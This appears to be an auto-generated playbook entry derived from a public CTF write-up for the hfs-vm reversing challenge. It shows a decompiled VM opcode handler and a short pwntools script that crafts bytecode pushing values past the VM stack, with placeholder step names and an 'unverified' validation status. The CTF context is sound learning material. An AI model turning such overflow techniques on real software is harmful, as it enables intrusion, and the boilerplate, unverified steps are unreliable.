# hfs-vm

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B618DBDEA675524D`
> Repository: perfectblue/ctf-writeups
> Original path: 2019/midnightsun-ctf-2019-quals/hfs-vm/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/midnightsun-ctf-2019-quals/hfs-vm/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** 2019
**Difficulty:** 

## Description

Public 2019 write-up for hfs-vm.

## Concept

Reproduce the documented solution for hfs-vm and recover the flag.

## Objective

Reproduce the documented solution for hfs-vm and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

python, pwntools

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
struct context {
	long socket_fd;
	long mmap_addr;
	short registers[14];
	short sp;
	short counter;
	short stack[32];
}

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
switch ( (_BYTE)opcode )
  {
    case 0:
      system_ls();
      goto LABEL_3;
    case 1:
      fwrite_shit(&com_buf, size_1);
      goto LABEL_3;
    case 2:
      if ( (unsigned int)getuid_shit(*(_WORD *)(buf + 1), (__uid_t *)&com_buf, size_1) )
        goto LABEL_6;
      goto LABEL_3;
    case 3:
      if ( !(unsigned int)sice_flag(&com_buf, size_1) )
        goto LABEL_3;
      goto LABEL_6;
    case 4:
      if ( (unsigned int)read_random(*(_WORD *)(buf + 1), &com_buf, size_1) )
      {
LABEL_6:
        opcode = 0xFFFFFFFFLL;
      }
      else
      {
LABEL_3:
        memcpy((void *)(global_shit + 2), &com_buf, *(unsigned __int16 *)global_shit);
        opcode = 0LL;
      }

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
from pwn import *

def loadreg(reg_num, val):
  return p64(0x2000 | (reg_num << 5) | (val << 16))

def debug():
  return p64(0xa)

def syscall():
  return p64(9)

def pushval(val):
  return p64(5 | 0x2000 | (val << 16))

code = loadreg(1, 3) + (pushval(0))*32 + syscall() + debug()
print len(code)
print code
```

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2019/midnightsun-ctf-2019-quals/hfs-vm/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2019/midnightsun-ctf-2019-quals/hfs-vm/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
